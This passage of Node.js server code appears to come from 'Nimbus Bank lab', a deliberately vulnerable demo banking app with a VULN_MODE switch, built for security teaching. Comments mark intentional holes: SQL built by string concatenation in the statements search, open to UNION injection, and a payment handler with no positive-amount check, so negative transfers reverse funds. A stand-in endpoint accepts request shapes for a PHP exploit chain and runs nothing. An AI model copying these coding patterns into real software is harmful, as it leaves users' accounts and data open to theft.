        row = VULN_MODE ? stmt.get() : stmt.get(u, p);
      } catch (e) {
        return json(res, 400, { ok: false, error: "invalid input" });
      }
      if (!row) return json(res, 401, { ok: false, error: "Invalid username or password" });

      const sid = newSession(row.id);
      return json(
        res,
        200,
        { ok: true, customer: { username: row.username, full_name: row.full_name } },
        { "set-cookie": `sid=${sid}; Path=/; HttpOnly; SameSite=Lax` },
      );
    }

    if (path === "/api/logout" && method === "POST") {
      const raw = req.headers.cookie || "";
      const m = raw.match(/(?:^|;\s*)sid=([a-f0-9]+)/);
      if (m) sessions.delete(m[1]);
      return json(res, 200, { ok: true }, { "set-cookie": "sid=; Path=/; Max-Age=0; SameSite=Lax" });
    }

    if (path === "/api/me") {
      const me = sessionCustomer(req);
      if (!me) return json(res, 401, { ok: false });
      return json(res, 200, {
        ok: true,
        customer: { username: me.username, full_name: me.full_name, id: me.id },
      });
    }

    if (path === "/api/accounts") {
      const me = sessionCustomer(req);
      if (!me) return json(res, 401, { ok: false });
      const rows = db.prepare("SELECT id, account_no, label, balance FROM accounts WHERE customer_id = ?").all(me.id);
      return json(res, 200, { ok: true, accounts: rows });
    }

    if (path === "/api/statements") {
      const me = sessionCustomer(req);
      if (!me) return json(res, 401, { ok: false });
      const q = url.searchParams.get("q") ?? "";

      // INTENTIONAL VULNERABILITY #2 and #3 — concatenation, so UNION and
      // comment-obfuscated UNION both work.
      const sql = VULN_MODE
        ? `SELECT description AS result FROM statements WHERE account_id = ${me.id} AND description LIKE '%${q}%'`
        : `SELECT description AS result FROM statements WHERE account_id = ? AND description LIKE ?`;

      let rows;
      try {
        const stmt = db.prepare(sql);
        rows = VULN_MODE ? stmt.all() : stmt.all(me.id, `%${q}%`);
      } catch (e) {
        return json(res, 400, { ok: false, error: "query failed" });
      }
      return json(res, 200, { ok: true, results: rows.map((r) => r.result) });
    }

    if (path === "/api/pay" && method === "POST") {
      const me = sessionCustomer(req);
      if (!me) return json(res, 401, { ok: false });
      const body = await readJson(req);
      const from = Number(body.from_account);
      const amount = Number(body.amount);

      const own = db.prepare("SELECT * FROM accounts WHERE id = ? AND customer_id = ?").get(from, me.id);
      if (!own) return json(res, 403, { ok: false, error: "not your account" });

      // INTENTIONAL VULNERABILITY #4 — with VULN_MODE on there is no
      // amount > 0 check, so a negative amount reverses the transfer: the
      // payee is debited and the sender credited. Turn VULN_MODE off to see
      // the same request rejected.
      if (!VULN_MODE && !(amount > 0)) {
        return json(res, 422, { ok: false, error: "amount must be greater than zero" });
      }

      // Accept either the payee's account number (what the bank UI posts) or
      // the numeric id (what the demo console posts).
      let dest;
      if (body.to_account_no !== undefined) {
        const needle = String(body.to_account_no).replace(/[\s-]/g, "");
        dest = db.prepare("SELECT * FROM accounts WHERE REPLACE(account_no, ' ', '') = ?").get(needle);
      } else {
        dest = db.prepare("SELECT * FROM accounts WHERE id = ?").get(Number(body.to_account));
      }
      if (!dest) return json(res, 404, { ok: false, error: "unknown payee account" });

      db.prepare("UPDATE accounts SET balance = balance - ? WHERE id = ?").run(amount, from);
      db.prepare("UPDATE accounts SET balance = balance + ? WHERE id = ?").run(amount, dest.id);

      const ts = new Date().toISOString().slice(0, 10);
      const ins = db.prepare(
        "INSERT INTO statements (account_id, description, amount, posted_at) VALUES (?, ?, ?, ?)",
      );
      ins.run(from, `Transfer to account ${dest.account_no}`, -amount, ts);
      ins.run(dest.id, `Transfer from account ${own.account_no}`, amount, ts);

      return json(res, 200, {
        ok: true,
        from_balance: db.prepare("SELECT balance FROM accounts WHERE id = ?").get(from).balance,
        to_balance: db.prepare("SELECT balance FROM accounts WHERE id = ?").get(dest.id).balance,
      });
    }

    // ---- PHP origin stand-in for the PHP2Shell beat -----------------------
    // This app is Node. /php/probe answers like a bare PHP endpoint (a page
    // that prints OK) so the request shapes in the console can be fired and
    // observed locally. It does NOT emulate the PHP engine: no heap, no
    // session.upload_progress decode, no UAF. A 200 here means "the request
    // reached the origin", never "the chain worked".
    if (path === "/php/probe") {
      if (method === "GET") {
        return send(res, 200, "<!doctype html><title>probe</title><p>OK</p>\n", {
          "content-type": "text/html; charset=utf-8",
          "x-powered-by": "PHP/8.4.26 (stand-in)",
        });
      }
      if (method === "POST") {
        const chunks = [];
        let size = 0;
        for await (const c of req) {
          size += c.length;
          if (size > 32 * 1024 * 1024) break;
          chunks.push(c);
        }
        const raw = Buffer.concat(chunks).toString("latin1");
        const progress = /name="PHP_SESSION_UPLOAD_PROGRESS"[\s\S]{0,200}/.exec(raw);
        const sid = /name="PHPSESSID"\r?\n\r?\n([^\r\n]+)/.exec(raw);
        return json(res, 200, {
          origin: "php-probe-stand-in",
          received_bytes: size,
          chunked: /chunked/i.test(String(req.headers["transfer-encoding"] || "")),
          content_length: req.headers["content-length"] || null,
          upload_progress_field: progress ? "present" : "absent",
          session_id: sid ? sid[1] : null,
          engine_executed: false,
          note: "Stand-in only. The real chain needs a PHP engine <= 8.4.26 on " +
                "Apache mod_php prefork; nothing is decoded or executed here.",
        }, { "x-powered-by": "PHP/8.4.26 (stand-in)" });
      }
    }

    return json(res, 404, { ok: false, error: "not found" });
  } catch (err) {
    console.error("[error]", err);
    return json(res, 500, { ok: false, error: "internal error" });
  }
});

server.listen(PORT, HOST, () => {
  console.log(`Nimbus Bank lab listening on http://${HOST}:${PORT}`);
  console.log(`  demo console : /demo-console`);
  console.log(`  vuln mode    : ${VULN_MODE ? "ON (intentionally vulnerable)" : "OFF (parameterised)"}`);
  console.log(`  db           : ${DB_PATH}`);
});
